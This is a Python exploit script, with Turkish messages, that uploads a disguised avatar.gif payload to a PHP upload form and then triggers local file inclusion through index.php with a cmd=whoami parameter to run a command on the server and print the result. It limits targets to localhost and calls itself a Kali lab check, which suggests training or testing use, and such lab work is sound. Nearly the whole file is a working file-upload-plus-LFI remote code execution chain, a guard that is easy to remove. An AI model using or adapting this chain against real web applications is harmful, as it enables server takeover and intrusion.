#!/usr/bin/env python3

import argparse
import html
import re
import sys
from pathlib import Path
from urllib.parse import urlparse

import requests

PROJECT = Path(__file__).resolve().parent
PAYLOAD = PROJECT / "uploads" / "avatar.gif"


def main():

    parser = argparse.ArgumentParser()
    parser.add_argument("--target", required=True)
    args = parser.parse_args()

    target = args.target.rstrip("/")
    parsed = urlparse(target)

    # Yalnızca yerel Kali laboratuvarı
    if parsed.scheme != "http" or parsed.hostname not in (
        "127.0.0.1", "localhost"
    ):
        sys.exit("Hata: Yalnızca yerel laboratuvar kullanılabilir.")

    if not PAYLOAD.is_file():
        sys.exit("Hata: uploads/avatar.gif bulunamadı.")

    session = requests.Session()
    session.trust_env = False

    print("[1] Hedef:", target)
    print("[2] avatar.gif yükleniyor...")

    with PAYLOAD.open("rb") as gif:
        response = session.post(
            target + "/upload.php",
            files={
                "avatar": (
                    "avatar.gif",
                    gif,
                    "image/gif"
                )
            },
            timeout=15
        )

    print("[+] Upload HTTP:", response.status_code)

    if not response.ok:
        sys.exit("Dosya yükleme başarısız.")

    match = re.search(
        r"Başarıyla yüklendi:\s*(uploads/[^\s<]+)",
        response.text
    )

    if not match:
        sys.exit("Dosya yolu alınamadı: " + response.text[:300])

    uploaded_path = match.group(1)
    print("[+] Dosya yolu:", uploaded_path)

    include_path = (PROJECT / uploaded_path).resolve()

    if PROJECT.resolve() not in include_path.parents:
        sys.exit("Geçersiz dosya yolu.")

    if not include_path.is_file():
        sys.exit("Yüklenen dosya bulunamadı.")

    print("[3] LFI ve sabit whoami kanıtı kontrol ediliyor...")

    result = session.get(
        target + "/index.php",
        params={
            "page": str(include_path),
            "cmd": "whoami"
        },
        timeout=15
    )

    print("[+] LFI HTTP:", result.status_code)

    # PHP tarafından oluşturulan pre bloğunu bul
    matches = re.findall(
        r"<pre>(.*?)</pre>",
        result.text,
        re.IGNORECASE | re.DOTALL
    )

    if matches:
        output = html.unescape(matches[-1]).strip()

        if output:
            print("\n[+] WHOAMI SONUCU:")
            print(output)
            print("\n[+] Laboratuvar kontrolü tamamlandı.")
            return

    print("[-] WHOAMI çıktısı bulunamadı.")
    print("[-] Ham yanıt:")
    print(result.text[:500])


if __name__ == "__main__":
    try:
        main()
    except requests.RequestException as error:
        sys.exit("HTTP hatası: " + str(error))
